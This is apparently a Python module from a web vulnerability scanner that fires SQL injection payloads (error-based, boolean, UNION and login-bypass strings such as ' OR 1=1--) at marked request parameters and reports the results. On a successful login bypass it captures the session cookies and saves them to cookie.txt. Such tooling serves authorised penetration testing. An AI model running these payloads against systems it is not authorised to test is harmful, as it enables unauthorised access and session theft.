#!/usr/bin/env python3
from __future__ import annotations

import os
import sys
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import parse_qsl, urlencode, urlparse, urlunparse

from src.core import http_client
from src.core.models import (
    HttpRequest,
    HttpResponse,
    TestMode,
    TestResult,
    capture_output,
)

ERROR_PAYLOADS: List[str] = [
    "'",
    "' OR 1=1--",
    "') OR 1=1--",
    '" OR 1=1--',
]

AUTH_BYPASS_PAYLOADS: List[str] = [
    "' OR '1'='1'--",
    "' OR 1=1--",
    "admin'--",
    "' OR 1=1-- -",
    "') OR 1=1--",
    "admin' OR '1'='1'--",
]

BOOLEAN_PAIRS: List[Tuple[str, str]] = [
    ("' OR '1'='1' -- ", "' OR '1'='2' -- "),
    ("') OR 1=1 -- ", "') OR 1=2 -- "),
    ("' OR 1=1-- -", "' OR 1=2-- -"),
]

UNION_MARKER = "SQLI_UNION_MARKER_98372"
UNION_PAYLOADS: List[str] = [
    f"' UNION SELECT '{UNION_MARKER}'-- ",
    f"' UNION ALL SELECT NULL,'{UNION_MARKER}'-- ",
    f"') UNION SELECT '{UNION_MARKER}'-- ",
]

SQL_ERROR_PATTERNS: List[str] = [
    "syntax error",
    "you have an error in your sql",
    "unterminated quoted string at or near",
    "invalid input syntax for",
    "unclosed quotation mark after the character string",
    "ora-",
    "sqlstate[",
    "database error",
    "sql error",
]

REFLECTION_FRAGMENTS: List[str] = [
    "union select",
    "or 1=1",
    "or '1'='1",
]

_AUTH_FIELDS = frozenset(
    {
        "username",
        "user",
        "uname",
        "usr",
        "login",
        "email",
        "mail",
        "user_name",
        "user_email",
        "userid",
        "user_id",
        "account",
        "password",
        "pass",
        "passwd",
        "pwd",
        "name",
        "admin",
    }
)

MARKER = "*"


def _body_text(resp: HttpResponse) -> str:
    return resp.body if isinstance(resp.body, str) else ""


def _snapshot(resp: HttpResponse) -> Dict[str, Any]:
    body = _body_text(resp)
    return {
        "status_code": resp.status_code,
        "body_length": len(body),
        "body_excerpt": body[:400],
    }


def _detect_dbms(resp: HttpResponse) -> Optional[str]:
    text = _body_text(resp).lower()
    headers = " ".join(str(v) for v in (resp.headers or {}).values()).lower()
    combined = f"{text} {headers}"
    for dbms, needles in [
        ("mysql", ["mysql", "mariadb"]),
        ("postgresql", ["postgresql", "pg_query", "psql:"]),
        ("sqlite", ["sqlite"]),
        ("mssql", ["microsoft sql", "mssql", "sqlserver"]),
    ]:
        if any(n in combined for n in needles):
            return dbms
    return None


def _check_errors(body_lower: str) -> List[str]:
    return [p for p in SQL_ERROR_PATTERNS if p in body_lower]


def _check_reflection(payload: str, body_lower: str) -> List[str]:
    pl = payload.lower()
    return [f for f in REFLECTION_FRAGMENTS if f in pl and f in body_lower]


def _len_delta(a: int, b: int, ratio: float = 0.15) -> bool:
    if a == 0 and b == 0:
        return False
    return abs(a - b) / max(1, max(a, b)) >= ratio


def _is_auth_field(name: str) -> bool:
    return name.lower().strip() in _AUTH_FIELDS


def _result(name: str, passed: bool, msg: str, **details: Any) -> TestResult:
    return TestResult(
        test_mode=TestMode.SQLI,
        test_name=name,
        passed=passed,
        message=msg,
        details=details,
    )


def _has_marker(val: str) -> bool:
    return MARKER in str(val)


def _strip_marker(val: str) -> str:
    """Remove the * from a value (for baseline requests)."""
    return str(val).replace(MARKER, "")


def _apply_payload(val: str, payload: str) -> str:
    """Replace * with payload.  'admin*' + '; id' -> 'admin; id'"""
    return str(val).replace(MARKER, payload, 1)


def _clean_params(params: Dict[str, Any]) -> Dict[str, Any]:
    """Return a copy with all * markers stripped (for baseline / canary)."""
    return {k: _strip_marker(str(v)) for k, v in params.items()}


def _marked_keys(params: Dict[str, Any]) -> List[str]:
    """Return keys whose values contain *."""
    return [str(k) for k, v in params.items() if _has_marker(str(v))]


def _send(request: HttpRequest) -> HttpResponse:
    resp = http_client.send(request)
    return resp


def _clone_body(req: HttpRequest, body: Dict) -> HttpRequest:
    return HttpRequest(
        method=req.method,
        url=req.url,
        headers=dict(req.headers or {}),
        body=body,
        cookies=dict(req.cookies or {}),
        timeout=req.timeout,
        test_mode=req.test_mode,
        verbose=req.verbose,
    )


def _clone_url(req: HttpRequest, url: str) -> HttpRequest:
    return HttpRequest(
        method=req.method,
        url=url,
        headers=dict(req.headers or {}),
        body=dict(req.body) if req.body else {},
        cookies=dict(req.cookies or {}),
        timeout=req.timeout,
        test_mode=req.test_mode,
        verbose=req.verbose,
    )


def _parse_query(url: str) -> Dict[str, str]:
    return dict(parse_qsl(urlparse(url).query, keep_blank_values=True))


def _set_query(url: str, params: Dict[str, str]) -> str:
    p = urlparse(url)
    return urlunparse(p._replace(query=urlencode(params)))


def _strip_query(url: str) -> str:
    return urlunparse(urlparse(url)._replace(query=""))


def _inject(
    req: HttpRequest,
    param: str,
    payload: str,
    source: str,
    body_params: Dict,
    query_params: Dict,
    base_url: str,
) -> HttpResponse:
    """Replace * in the target param with payload, send, return response."""
    if source == "body":
        mutated = {
            k: (
                _apply_payload(str(v), payload)
                if str(k) == param
                else _strip_marker(str(v))
            )
            for k, v in body_params.items()
        }
        return _send(_clone_body(req, mutated))
    else:
        mutated = {
            k: (
                _apply_payload(str(v), payload) if k == param else _strip_marker(str(v))
            )
            for k, v in query_params.items()
        }
        return _send(_clone_url(req, _set_query(base_url, mutated)))


_NO_MARKER_MSG = (
    "No injection marker (*) found in any parameter value. "
    "Mark the injection point with *, e.g. -d 'username=admin*&password=test' "
    "or URL '?id=1*'"
)


_SPINNER = ["|", "/", "-", "\\"]
_spin_idx = 0


def _progress(msg: str, verbose: bool, *, newline: bool = False) -> None:
    """Write a transient progress line (overwritten by next call)."""
    global _spin_idx
    if not verbose:
        return
    frame = _SPINNER[_spin_idx % len(_SPINNER)]
    _spin_idx += 1
    end = "\n" if newline else "\r"
    sys.stdout.write(f"  {frame} {msg:<72}{end}")
    sys.stdout.flush()


def _hit(msg: str) -> None:
    """Print a finding as it happens (always shown)."""
    sys.stdout.write(f"\r  [!] {msg:<72}\n")
    sys.stdout.flush()


_SEV_LABELS = {
    "auth_bypass_sqli": ("CRITICAL"),
    "error_based_sqli": ("HIGH"),
    "union_based_sqli": ("HIGH"),
    "boolean_based_sqli": ("MEDIUM"),
    "reflection_sqli": ("INFO"),
}


def _print_report(
    results: List[TestResult],
    found: Dict[str, bool],
    dbms_hint: Optional[str],
    bl_status: int,
    bl_len: int,
    targets: List[Tuple[str, str]],
    request_url: str,
) -> None:
    W = 70
    vulns = [r for r in results if not r.passed]

    print("\n" + "=" * W)
    print("  SQLi SCAN REPORT,", "VULNERABILITIES FOUND" if vulns else "CLEAN")
    print("=" * W)
    print(f"  Target  : {request_url}")
    print(f"  Params  : {', '.join(f'{p} ({s})' for p, s in targets)}")
    print(
        f"  Baseline: {bl_status}  len={bl_len}"
        + (f"  dbms={dbms_hint}" if dbms_hint else "")
    )
    print("-" * W)

    if not vulns:
        print("  No SQL injection indicators found.")
        print("=" * W)
        return

    for r in vulns:
        d = r.details
        sev = _SEV_LABELS.get(r.test_name, "INFO")
        print(f"\n  [{sev}] {r.test_name}")
        print(f"  param   : {d.get('param', '?')}")

        if r.test_name == "auth_bypass_sqli":
            print(f"  payload : {d.get('payload', '?')}")
            print(
                f"  status  : {d.get('baseline_status')} -> {d.get('injected_status')}"
            )
            for ck, cv in (d.get("cookies") or {}).items():
                print(f"  cookie  : {ck}={cv[:60]}{'...' if len(cv) > 60 else ''}")
            if d.get("cookies"):
                print("  saved   : cookie.txt")
        elif r.test_name == "error_based_sqli":
            print(f"  payload : {d.get('payload', '?')}")
            matched = d.get("matched", [])
            if matched:
                print(f"  pattern : {matched[0]}")
        elif r.test_name == "boolean_based_sqli":
            print(f"  true    : {d.get('true_payload', '?')}")
            print(f"  false   : {d.get('false_payload', '?')}")
            print(
                f"  lengths : {d.get('len_true')} / {d.get('len_false')} (baseline {bl_len})"
            )
        elif r.test_name == "union_based_sqli":
            print(f"  payload : {d.get('payload', '?')}")
        elif r.test_name == "reflection_sqli":
            print(f"  payload : {d.get('payload', '?')}")
            reflected = d.get("reflected", [])
            if reflected:
                print(f"  fragment: {reflected[0]}")

    categories_hit = [c for c, hit in found.items() if hit]
    print(
        f"\n  {len(vulns)} finding(s), {', '.join(categories_hit) if categories_hit else 'none'}"
    )
    print("=" * W)


_NO_MARKER_MSG = (
    "No injection marker (*) found in any parameter value. "
    "Mark the injection point with *, e.g. -d 'username=admin*&password=test' "
    "or URL '?id=1*'"
)


def run_sqli_tests(
    request: HttpRequest, *, output_path: Optional[str] = None
) -> List[TestResult]:
    results: List[TestResult] = []

    body_params: Dict[str, Any] = (
        dict(request.body) if isinstance(request.body, dict) and request.body else {}
    )
    query_params: Dict[str, str] = _parse_query(request.url)
    base_url = _strip_query(request.url) if query_params else request.url

    if not body_params and not query_params:
        return [
            _result(
                "sqli_precheck",
                False,
                "No params found (need body data or query params)",
                url=request.url,
            )
        ]

    # Only test params that have the * marker
    body_targets = [(k, "body") for k in _marked_keys(body_params)]
    query_targets = [(k, "query") for k in _marked_keys(query_params)]
    targets = body_targets + query_targets

    if not targets:
        return [_result("sqli_precheck", False, _NO_MARKER_MSG)]

    # Baseline: send with * stripped out (clean values)
    clean_body = _clean_params(body_params) if body_params else {}
    clean_qp = _clean_params(query_params) if query_params else {}
    clean_url = _set_query(base_url, clean_qp) if clean_qp else base_url

    baseline_req = HttpRequest(
        method=request.method,
        url=clean_url,
        headers=dict(request.headers or {}),
        body=clean_body,
        cookies=dict(request.cookies or {}),
        timeout=request.timeout,
        test_mode=request.test_mode,
        verbose=request.verbose,
    )

    if request.verbose:
        print(f"\n  Target: {request.url}")
        print(f"  Params: {', '.join(p for p, _ in targets)}")
        _progress("Sending baseline request...", request.verbose)

    baseline = _send(baseline_req)
    dbms_hint = _detect_dbms(baseline)
    bl_status = baseline.status_code
    bl_len = len(_body_text(baseline))

    if request.verbose:
        _progress(
            f"Baseline: status={bl_status}  len={bl_len}"
            + (f"  dbms={dbms_hint}" if dbms_hint else ""),
            request.verbose,
            newline=True,
        )

    # Canary: garbage (non-SQL) to distinguish app errors from SQLi signals
    canary_body = (
        {k: f"{v}xyzzy42" for k, v in clean_body.items()} if clean_body else {}
    )
    canary_qp = {k: f"{v}xyzzy42" for k, v in clean_qp.items()} if clean_qp else {}
    canary_url = _set_query(base_url, canary_qp) if canary_qp else clean_url
    canary_req = HttpRequest(
        method=request.method,
        url=canary_url,
        headers=dict(request.headers or {}),
        body=canary_body or {},
        cookies=dict(request.cookies or {}),
        timeout=request.timeout,
        test_mode=request.test_mode,
        verbose=request.verbose,
    )
    canary = _send(canary_req)
    canary_status = canary.status_code

    found = {
        "error": False,
        "boolean": False,
        "union": False,
        "auth_bypass": False,
        "reflection": False,
    }

    inj_args = (body_params, query_params, base_url)

    def _common_checks(resp: HttpResponse, param: str, payload: str) -> None:
        nonlocal dbms_hint
        dbms_hint = dbms_hint or _detect_dbms(resp)
        bl = _body_text(resp).lower()

        if not found["error"]:
            matched = _check_errors(bl)
            if matched:
                found["error"] = True
                _hit(f"SQL error detected on '{param}', patterns: {matched[:3]}")
                results.append(
                    _result(
                        "error_based_sqli",
                        False,
                        f"SQL error patterns in response (param '{param}')",
                        param=param,
                        payload=payload,
                        matched=matched,
                        dbms_hint=dbms_hint,
                        response=_snapshot(resp),
                    )
                )

        if not found["reflection"]:
            reflected = _check_reflection(payload, bl)
            if reflected:
                found["reflection"] = True
                _hit(f"SQL reflection on '{param}', fragments: {reflected}")
                results.append(
                    _result(
                        "reflection_sqli",
                        False,
                        f"SQL fragments reflected unsanitized (param '{param}')",
                        param=param,
                        payload=payload,
                        reflected=reflected,
                        response=_snapshot(resp),
                    )
                )

    for param, source in targets:
        if found["auth_bypass"]:
            break

        if request.verbose:
            print(f"\n  Testing: {param} ({source})")

        # 1) Error-based
        for i, payload in enumerate(ERROR_PAYLOADS):
            _progress(
                f"Error-based [{i + 1}/{len(ERROR_PAYLOADS)}] on '{param}'",
                request.verbose,
            )
            resp = _inject(request, param, payload, source, *inj_args)
            _common_checks(resp, param, payload)

        if request.verbose:
            status = "HIT" if found["error"] else "clean"
            _progress(
                f"Error-based on '{param}': {status}", request.verbose, newline=True
            )

        # 2) Auth bypass (only for auth-looking fields)
        if _is_auth_field(param) and not found["auth_bypass"]:
            for i, payload in enumerate(AUTH_BYPASS_PAYLOADS):
                if found["auth_bypass"]:
                    break
                _progress(
                    f"Auth bypass [{i + 1}/{len(AUTH_BYPASS_PAYLOADS)}] on '{param}'",
                    request.verbose,
                )
                resp = _inject(request, param, payload, source, *inj_args)
                _common_checks(resp, param, payload)

                rs = resp.status_code
                rl = len(_body_text(resp))
                body_lower = _body_text(resp).lower()
                signals = []

                if bl_status >= 400 and 200 <= rs < 400:
                    signals.append(f"status {bl_status} -> {rs}")
                if bl_status in (401, 403) and rs in (301, 302, 303, 307, 308):
                    signals.append(f"redirect {rs} from blocked {bl_status}")
                if rs < 400 and _len_delta(bl_len, rl, 0.20) and rl > bl_len:
                    signals.append(f"body grew {bl_len} -> {rl}")
                if resp.cookies and not baseline.cookies:
                    signals.append("new cookies set")
                # Ignore if canary also triggers the same status shift
                if bl_status >= 400 and 200 <= canary_status < 400:
                    signals.clear()

                # --- Cookie / auth-success heuristic ---
                # Check response headers for Set-Cookie
                resp_headers_lower = {
                    k.lower(): v for k, v in (resp.headers or {}).items()
                }
                has_set_cookie = "set-cookie" in resp_headers_lower
                has_resp_cookies = bool(resp.cookies)

                # Check body for auth-success indicators
                auth_success_indicators = [
                    "login successful",
                    "authentication successful",
                    "logged in",
                    "welcome",
                    '"status": "success"',
                    '"status":"success"',
                    "'status': 'success'",
                    '"token"',
                    '"access_token"',
                    '"session_id"',
                    '"authenticated": true',
                    '"authenticated":true',
                    '"isadmin"',
                    '"is_admin"',
                ]
                body_has_auth_success = any(
                    ind in body_lower for ind in auth_success_indicators
                )

                cookie_bypass = (
                    (has_set_cookie or has_resp_cookies)
                    and rs < 400
                    and body_has_auth_success
                )

                if cookie_bypass:
                    # Collect all cookies (from resp.cookies + Set-Cookie header)
                    cookies_to_save: Dict[str, str] = {}
                    if resp.cookies:
                        cookies_to_save.update(resp.cookies)

                    if not found["auth_bypass"]:
                        signals.append(
                            "auth bypass confirmed (cookie received with success response)"
                        )

                    # Save cookies to cookie.txt
                    cookie_path = os.path.join(os.getcwd(), "cookie.txt")
                    try:
                        with open(cookie_path, "w") as f:
                            f.write("# SQLi Auth Bypass (cookies captured)\n")
                            f.write(f"# Payload: {payload}\n")
                            f.write(f"# Target param: {param}\n")
                            f.write(f"# URL: {request.url}\n\n")
                            for ck, cv in cookies_to_save.items():
                                f.write(f"{ck}={cv}\n")
                            if has_set_cookie:
                                f.write(
                                    "\n# Raw Set-Cookie header:\n"
                                    f"# {resp_headers_lower.get('set-cookie', '')}\n"
                                )
                    except OSError:
                        pass

                    # Print exploit confirmation immediately
                    print()
                    print("  " + "=" * 66)
                    print("  AUTH BYPASS via SQLi!")
                    print("  " + "=" * 66)
                    print(f"    Parameter : {param}")
                    print(f"    Payload   : {payload}")
                    print(f"    Status    : {bl_status} -> {rs}")
                    if cookies_to_save:
                        for ck, cv in cookies_to_save.items():
                            display = cv if len(cv) <= 60 else cv[:57] + "..."
                            print(f"    Cookie    : {ck}={display}")
                    print("    Saved to  : cookie.txt")
                    print("  " + "=" * 66)

                    found["auth_bypass"] = True
                    results.append(
                        _result(
                            "auth_bypass_sqli",
                            False,
                            f"Auth bypass EXPLOITED on '{param}'",
                            param=param,
                            payload=payload,
                            signals=signals,
                            baseline_status=bl_status,
                            injected_status=rs,
                            cookies=cookies_to_save,
                            dbms_hint=dbms_hint,
                            response=_snapshot(resp),
                        )
                    )

                elif signals:
                    _hit(f"Auth bypass signals on '{param}': {signals}")
                    found["auth_bypass"] = True
                    results.append(
                        _result(
                            "auth_bypass_sqli",
                            False,
                            f"Possible auth bypass on '{param}'",
                            param=param,
                            payload=payload,
                            signals=signals,
                            baseline_status=bl_status,
                            injected_status=rs,
                            dbms_hint=dbms_hint,
                            response=_snapshot(resp),
                        )
                    )

            if request.verbose and not found["auth_bypass"]:
                _progress(
                    f"Auth bypass on '{param}': clean",
                    request.verbose,
                    newline=True,
                )

        # Skip remaining test categories once auth bypass is confirmed
        if found["auth_bypass"]:
            continue

        # 3) Boolean-based
        for i, (tp, fp) in enumerate(BOOLEAN_PAIRS):
            _progress(
                f"Boolean-based [{i + 1}/{len(BOOLEAN_PAIRS)}] on '{param}'",
                request.verbose,
            )
            t_resp = _inject(request, param, tp, source, *inj_args)
            f_resp = _inject(request, param, fp, source, *inj_args)

            _common_checks(t_resp, param, tp)
            _common_checks(f_resp, param, fp)

            tl = len(_body_text(t_resp))
            fl = len(_body_text(f_resp))
            status_diff = t_resp.status_code != f_resp.status_code
            len_diff = _len_delta(tl, fl, 0.10)

            if not (status_diff or len_diff):
                continue

            t_near_bl = t_resp.status_code == bl_status and not _len_delta(
                bl_len, tl, 0.10
            )
            f_away_bl = f_resp.status_code != bl_status or _len_delta(bl_len, fl, 0.10)

            if t_near_bl and f_away_bl:
                found["boolean"] = True
                _hit(
                    f"Boolean SQLi on '{param}', "
                    f"true={t_resp.status_code}/{tl}B  false={f_resp.status_code}/{fl}B"
                )
                results.append(
                    _result(
                        "boolean_based_sqli",
                        False,
                        f"Boolean SQLi on '{param}'",
                        param=param,
                        true_payload=tp,
                        false_payload=fp,
                        status_true=t_resp.status_code,
                        status_false=f_resp.status_code,
                        len_true=tl,
                        len_false=fl,
                        len_baseline=bl_len,
                        dbms_hint=dbms_hint,
                    )
                )

        if request.verbose:
            status = "HIT" if found["boolean"] else "clean"
            _progress(
                f"Boolean-based on '{param}': {status}", request.verbose, newline=True
            )

        # 4) Union-based
        for i, payload in enumerate(UNION_PAYLOADS):
            _progress(
                f"Union-based [{i + 1}/{len(UNION_PAYLOADS)}] on '{param}'",
                request.verbose,
            )
            resp = _inject(request, param, payload, source, *inj_args)
            _common_checks(resp, param, payload)
            if (
                resp.status_code < 400
                and UNION_MARKER.lower() in _body_text(resp).lower()
            ):
                found["union"] = True
                _hit(f"Union injection on '{param}' (marker reflected in response)")
                results.append(
                    _result(
                        "union_based_sqli",
                        False,
                        f"Union marker reflected (param '{param}')",
                        param=param,
                        payload=payload,
                        dbms_hint=dbms_hint,
                        response=_snapshot(resp),
                    )
                )

        if request.verbose:
            status = "HIT" if found["union"] else "clean"
            _progress(
                f"Union-based on '{param}': {status}", request.verbose, newline=True
            )

    with capture_output(output_path):
        _print_report(
            results, found, dbms_hint, bl_status, bl_len, targets, request.url
        )

    if output_path:
        print(f"  Report saved to: {output_path}")

    return results
